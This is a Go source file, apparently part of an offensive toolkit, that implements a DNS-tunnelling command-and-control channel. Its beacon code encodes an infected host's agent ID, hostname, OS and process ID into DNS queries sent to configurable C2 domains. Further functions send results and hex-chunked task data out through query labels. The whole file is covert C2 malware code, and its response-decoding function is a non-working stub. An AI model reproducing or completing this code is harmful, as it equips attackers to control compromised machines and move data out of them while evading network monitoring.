package c2

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net"
	"strings"
	"time"

	"alfannan/core"
)

type DNSProtocol struct {
	Config   core.C2Config
	Crypto   *CryptoManager
	Domains  []string
	Resolver string
	MaxLabel int
}

func NewDNSProtocol(cfg core.C2Config) *DNSProtocol {
	domains := strings.Split(cfg.Domains, ",")
	if len(domains) == 0 || domains[0] == "" {
		domains = []string{"c2.local"}
	}

	resolver := cfg.DNSResolver
	if resolver == "" {
		resolver = "8.8.8.8"
	}

	return &DNSProtocol{
		Config:   cfg,
		Domains:  domains,
		Resolver: resolver + ":53",
		MaxLabel: 63,
		Crypto:   NewCryptoManager(cfg.PSK),
	}
}

func (p *DNSProtocol) Beacon(agent *Agent) ([]Task, error) {
	encoded, err := p.encodeBeacon(agent)
	if err != nil {
		return nil, err
	}

	responses, err := p.sendDNSQuery(encoded)
	if err != nil {
		return nil, err
	}

	tasks, err := p.decodeResponse(responses)
	if err != nil {
		return nil, nil
	}

	return tasks, nil
}

func (p *DNSProtocol) encodeBeacon(agent *Agent) (string, error) {
	data := fmt.Sprintf("%s.%s.%s.%d",
		agent.ID[:8],
		agent.Hostname,
		agent.OS,
		agent.PID,
	)

	domain := p.selectDomain()
	return fmt.Sprintf("%s.%s", data, domain), nil
}

func (p *DNSProtocol) sendDNSQuery(query string) ([]string, error) {
	conn, err := net.DialTimeout("udp", p.Resolver, 5*time.Second)
	if err != nil {
		return nil, err
	}
	defer conn.Close()

	dnsQuery := p.buildDNSQuery(query)
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	_, err = conn.Write(dnsQuery)
	if err != nil {
		return nil, err
	}

	resp := make([]byte, 4096)
	n, err := conn.Read(resp)
	if err != nil {
		return nil, err
	}

	return p.parseDNSResponse(resp[:n]), nil
}

func (p *DNSProtocol) buildDNSQuery(domain string) []byte {
	var buf []byte

	id := uint16(time.Now().UnixNano() & 0xFFFF)
	buf = binary.BigEndian.AppendUint16(buf, id)

	flags := uint16(0x0100)
	buf = binary.BigEndian.AppendUint16(buf, flags)

	qdcount := uint16(1)
	buf = binary.BigEndian.AppendUint16(buf, qdcount)
	buf = binary.BigEndian.AppendUint16(buf, 0)
	buf = binary.BigEndian.AppendUint16(buf, 0)
	buf = binary.BigEndian.AppendUint16(buf, 0)

	for _, label := range strings.Split(domain, ".") {
		buf = append(buf, byte(len(label)))
		buf = append(buf, []byte(label)...)
	}
	buf = append(buf, 0x00)

	qtype := uint16(1)
	buf = binary.BigEndian.AppendUint16(buf, qtype)
	qclass := uint16(1)
	buf = binary.BigEndian.AppendUint16(buf, qclass)

	return buf
}

func (p *DNSProtocol) parseDNSResponse(resp []byte) []string {
	if len(resp) < 12 {
		return nil
	}

	ancount := int(binary.BigEndian.Uint16(resp[6:8]))
	if ancount == 0 {
		return nil
	}

	var responses []string
	offset := 12

	for i := 0; i < ancount; i++ {
		for offset < len(resp) && resp[offset] != 0 {
			if resp[offset]&0xC0 == 0xC0 {
				offset += 2
				break
			}
			offset += int(resp[offset]) + 1
		}
		offset += 1

		if offset+10 > len(resp) {
			break
		}

		rdlength := int(binary.BigEndian.Uint16(resp[offset+8 : offset+10]))
		offset += 10

		if offset+rdlength > len(resp) {
			break
		}

		if rdlength == 4 {
			ip := net.IP(resp[offset : offset+4])
			responses = append(responses, ip.String())
		} else if rdlength == 16 {
			responses = append(responses, base64.StdEncoding.EncodeToString(resp[offset:offset+rdlength]))
		}

		offset += rdlength
	}

	return responses
}

func (p *DNSProtocol) decodeResponse(responses []string) ([]Task, error) {
	for _, resp := range responses {
		if len(resp) > 20 && strings.Contains(resp, ".") {
			parts := strings.SplitN(resp, ".", 2)
			if len(parts) == 2 {
				hexData := parts[0]
				if _, err := hex.DecodeString(hexData); err == nil {
					return nil, nil
				}
			}
		}
	}

	return nil, nil
}

func (p *DNSProtocol) selectDomain() string {
	n := time.Now().UnixNano()
	idx := int(n) % len(p.Domains)
	return p.Domains[idx]
}

func (p *DNSProtocol) SendResult(result *Result) error {
	data := fmt.Sprintf("result.%s.%s.%s",
		result.AgentID[:8],
		result.TaskID[:8],
		p.selectDomain(),
	)

	_, err := p.sendDNSQuery(data)
	return err
}

func (p *DNSProtocol) SendTask(agentID, taskID string, data []byte) error {
	encoded := hex.EncodeToString(data)
	maxChunk := p.MaxLabel

	for i := 0; i < len(encoded); i += maxChunk {
		end := i + maxChunk
		if end > len(encoded) {
			end = len(encoded)
		}

		chunk := fmt.Sprintf("%s.%s.%s",
			encoded[i:end],
			agentID[:8],
			p.selectDomain(),
		)

		_, err := p.sendDNSQuery(chunk)
		if err != nil {
			return err
		}
	}

	return nil
}


